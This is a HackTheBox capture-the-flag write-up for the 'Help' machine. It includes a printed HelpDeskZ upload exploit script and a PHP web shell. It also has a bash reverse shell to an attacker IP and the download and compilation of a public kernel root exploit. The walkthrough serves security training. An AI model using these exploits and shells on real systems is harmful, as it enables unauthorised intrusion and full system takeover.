---
title: "Help HackTheBox Writeup: HelpDeskZ Upload and Kernel Escalation"
description: >-
  Help HackTheBox Linux writeup covering HelpDeskZ file upload, web shell
  access, and local kernel privilege escalation.
icon: linux
layout:
  title:
    visible: true
---

# Help

{% embed url="https://app.hackthebox.com/machines/Help" %}

{% hint style="warning" %}
**Skills:**

* Web directory enumeration
* HelpDeskZ arbitrary file upload
* Linux kernel privilege escalation
{% endhint %}

## Reconnaissance

### Workspace setup

Create directories for scan results, discovered content, exploits, and helper scripts.

```bash
mkdir {nmap,content,exploits,scripts}
```

<figure><img src="../../../.gitbook/assets/image (1210).png" alt=""><figcaption></figcaption></figure>

### Connectivity check

Confirm that the target is reachable. The TTL indicates a Linux host. Set the target for local tooling.

```bash
ping -c 1 10.129.230.159

settarget Help 10.129.230.159
```

<figure><img src="../../../.gitbook/assets/image (1211).png" alt=""><figcaption></figcaption></figure>

### Port discovery

Run a full TCP scan to identify open ports.

```bash
nmap -p- --open -Pn -sS -n --min-rate 5000 10.129.230.159 -oG allPorts
```

The scan identifies ports `22`, `80`, and `3000`.

<figure><img src="../../../.gitbook/assets/image (1238).png" alt=""><figcaption></figcaption></figure>

Run a targeted service and version scan.

```bash
nmap -sCV -p22,80,3000 10.129.230.159 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1244).png" alt=""><figcaption></figcaption></figure>

Add the target hostname to `/etc/hosts`.

```bash
nano /etc/hosts
```

<figure><img src="../../../.gitbook/assets/image (1247).png" alt=""><figcaption></figcaption></figure>

### Web enumeration

Port `80` serves the default Apache page.

<figure><img src="../../../.gitbook/assets/image (1249).png" alt=""><figcaption></figcaption></figure>

Use Gobuster to discover web directories.

{% code overflow="wrap" %}
```bash
gobuster dir -u http://help.htb -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -t 100
```
{% endcode %}

The scan discovers the `/support` application.

<figure><img src="../../../.gitbook/assets/image (1268).png" alt=""><figcaption></figcaption></figure>

The application uses the HelpDeskZ help desk platform.

<figure><img src="../../../.gitbook/assets/image (1277).png" alt=""><figcaption></figcaption></figure>

## Initial access

Search for public HelpDeskZ exploits. An arbitrary file upload vulnerability works without authentication.

{% code overflow="wrap" %}
```bash
searchsploit helpdeskz
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1286).png" alt=""><figcaption></figcaption></figure>

The exploit calculates the upload path from the file name and upload timestamp.

{% code overflow="wrap" %}
```python
import sys
import requests
import hashlib
from time import time


def md5(data):
    return hashlib.md5(data).hexdigest()


def get(base, filename, at):
    uploaded_file = "{}/uploads/tickets/{}.{}".format(
        base.rstrip("/"), md5(filename + str(at)), filename.split(".")[-1]
    )

    r = requests.get(uploaded_file)
    if r.status_code == 200:
        return uploaded_file


def main(argv):
    if len(sys.argv) < 3:
        print("USAGE: {} HELPDESKZ_URL FILENAME".format(argv[0]))
        return
    for i in range(1000):
        url = get(argv[1], argv[2], int(time() - i))
        if url is not None:
            print(url)
            return
    print("Oops ... not found")


if __name__ == "__main__":
    main(sys.argv)
```
{% endcode %}

Run the exploit against the HelpDeskZ instance.

{% code overflow="wrap" %}
```bash
python2 exploit.py http://help.htb/support/ cmd.php 
```
{% endcode %}

Upload a minimal PHP web shell as `cmd.php`.

{% code overflow="wrap" %}
```bash
<?php
echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
?>
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1280).png" alt=""><figcaption></figcaption></figure>

The exploit returns the uploaded file path.

* [Uploaded web shell](http://help.htb/support/uploads/tickets/570cb591d88c7ef87a44cae4f86e3c4d.php)

Confirm remote command execution.

{% code overflow="wrap" %}
```bash
http://help.htb/support/uploads/tickets/570cb591d88c7ef87a44cae4f86e3c4d.php?cmd=id
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1285).png" alt=""><figcaption></figcaption></figure>

Read the user flag.

{% code overflow="wrap" %}
```bash
?cmd=cat /home/help/user.txt
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1287).png" alt=""><figcaption></figcaption></figure>

Start a listener for a reverse shell.

{% code overflow="wrap" %}
```bash
nc -nvlp 443
```
{% endcode %}

Execute the following command through the web shell.

{% code overflow="wrap" %}
```bash
bash -c "bash -i >%26 /dev/tcp/10.10.15.2/443 0>%261"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1289).png" alt=""><figcaption></figcaption></figure>

### Shell stabilization

Upgrade the shell to a fully interactive TTY.

{% code overflow="wrap" %}
```
script /dev/null -c bash
# Press Ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```
{% endcode %}

### Privilege escalation

The `help` home directory contains the Node.js application exposed on port `3000`.

<figure><img src="../../../.gitbook/assets/image (1308).png" alt=""><figcaption></figcaption></figure>

Search the application files for stored passwords.

{% code overflow="wrap" %}
```bash
grep -RIn --exclude-dir=node_modules "password" .
```
{% endcode %}

The search reveals credentials in multiple files.

<figure><img src="../../../.gitbook/assets/image (1314).png" alt=""><figcaption></figcaption></figure>

* helpme@helpme.com
* 5d3c93182bb20f07b994a7f617e99cff

Crack the MD5 hash with CrackStation.

{% embed url="https://crackstation.net/" %}

The password is weak:

* godhelpmeplz

<figure><img src="../../../.gitbook/assets/image (1315).png" alt=""><figcaption></figcaption></figure>

Identify the installed operating system version.

{% code overflow="wrap" %}
```bash
cat /etc/os-release
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1321).png" alt=""><figcaption></figcaption></figure>

The host runs Ubuntu `16.04` with kernel `4.4.0-116`. This version matches a public local privilege escalation exploit.

{% embed url="https://www.exploit-db.com/exploits/44298" %}

Download the raw exploit source.

{% embed url="https://www.exploit-db.com/raw/44298" %}

Host the exploit on the attacker machine.

{% code overflow="wrap" %}
```bash
wget https://www.exploit-db.com/raw/44298

python3 -m http.server 8081
```
{% endcode %}

Download it from the target.

{% code overflow="wrap" %}
```bash
wget http://10.10.15.2:8081/44298
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1322).png" alt=""><figcaption></figcaption></figure>

Compile and execute the exploit.

{% code overflow="wrap" %}
```bash
mv 44298 exploit.c
gcc -o exploit exploit.c

./exploit
```
{% endcode %}

The exploit returns a shell as `root`.

<figure><img src="../../../.gitbook/assets/image (1324).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/image (1335).png" alt="" width="563"><figcaption></figcaption></figure>
